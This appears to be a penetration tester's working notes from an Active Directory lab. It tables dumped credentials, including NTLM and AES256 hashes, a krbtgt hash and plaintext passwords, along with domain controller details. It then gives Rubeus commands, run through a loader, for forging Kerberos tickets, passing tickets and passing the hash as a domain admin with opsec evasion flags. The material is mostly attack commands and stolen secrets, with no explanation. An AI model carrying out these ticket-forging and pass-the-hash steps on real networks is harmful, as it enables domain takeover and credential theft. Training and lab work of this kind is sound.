| **Account**  | **NTLM**                           | **AES256**                                                         | **Plain**                                                   |
| ------------ | ---------------------------------- | ------------------------------------------------------------------ | ----------------------------------------------------------- |
| studentuser  | `9bd77a6b8aad7453b51cd9b65345b8ba` | -                                                                  | `Su@2548489942219067`                                       |
| studentadmin | `97daeac345542c952eea4446471ca158` | -                                                                  | `P@ssS3cretforuservirtualmachineAdm!nthatitisnotguessable!` |
| studvm$      | `0e65a4eff8a8baed729b06287619e45d` | -                                                                  | (binary)                                                    |
| mgmtsrv$     | `85a272741de0b011cdb2636877f36e6e` | `53a5be2f748bf6bbb5ec5510ae7e63c03b1c9c7af9b23ae81c2fc569350e0e91` | (binary)                                                    |
| techservice  | `c1c22b74ac5f2254b877937fe735fba1` | `33d9d2c02e1a3a006cdb18f5ab00fdf4f669456407ebdacbf417cd2f33be4263` | -                                                           |
| techadmin    | -                                  | -                                                                  | -                                                           |
|              |                                    |                                                                    |                                                             |
|              |                                    |                                                                    |                                                             |
| Account      | NTLM                               | SHA1                                                               |                                                             |
| `techsrv30$` | `2d89c0b99def039da7f6e4ae4f3768d5` | `ebf05f2a6c127d7ba7df37b67077d7cd58499090`                         |                                                             |


| |ค่า|
|---|---|
|**Domain**|`tech.corp`|
|**DC hostname**|`tech-dc`|
|**DC FQDN**|`tech-dc.tech.corp`|
|**DC IP**|`172.16.4.5`|
|**CA Name**|`tech-tech-dc-CA`|

|         |             |                                  |
| ------- | ----------- | -------------------------------- |
| **RID** | **Account** | **NTLM Hash**                    |
| 500     | techadmin   | 89b328bd1f40c088e1ba7646013a867a |
| 502     | krbtgt      | faf74b7984135d3e4cc0e7d314b71d8b |
| 1000    | tech-dc$    | 848cb5e7af7669d86d048d33fb5da035 |
| 1103    | MGMTSRV$    | 85a272741de0b011cdb2636877f36e6e |
| 1104    | TECHSRV30$  | 2d89c0b99def039da7f6e4ae4f3768d5 |
| 1105    | ADMINSRV86$ | 17dc21187ae6222c7809aded41b64d02 |
| 1106    | STUDVM$     | 0e65a4eff8a8baed729b06287619e45d |
| 1107    | studentuser | 9bd77a6b8aad7453b51cd9b65345b8ba |
| 1108    | techservice | c1c22b74ac5f2254b877937fe735fba1 |
| 1109    | causer      | ac29f68d3ae33a95ed91219b220a520b |
| 1110    | puretech    | 29ab86c5c4d2aab957763e5c1720486d |
| 1112    | FINANCE$    | 837402eafa59aa1cc1155ed08f112df3 |

```
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /rc4:163373571e6c3e09673010fd60accdf0 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

```
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgs /service:cifs/eurocorp-dc.eurocorp.LOCAL /dc:eurocorp-dc.eurocorp.LOCAL /ptt /ticket:doIGPjCCBjqgAwIBBaED...
```

```
.\Loader.exe -path .\Rubeus.exe -args asktgt /user:techadmin /rc4:89b328bd1f40c088e1ba7646013a867a /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```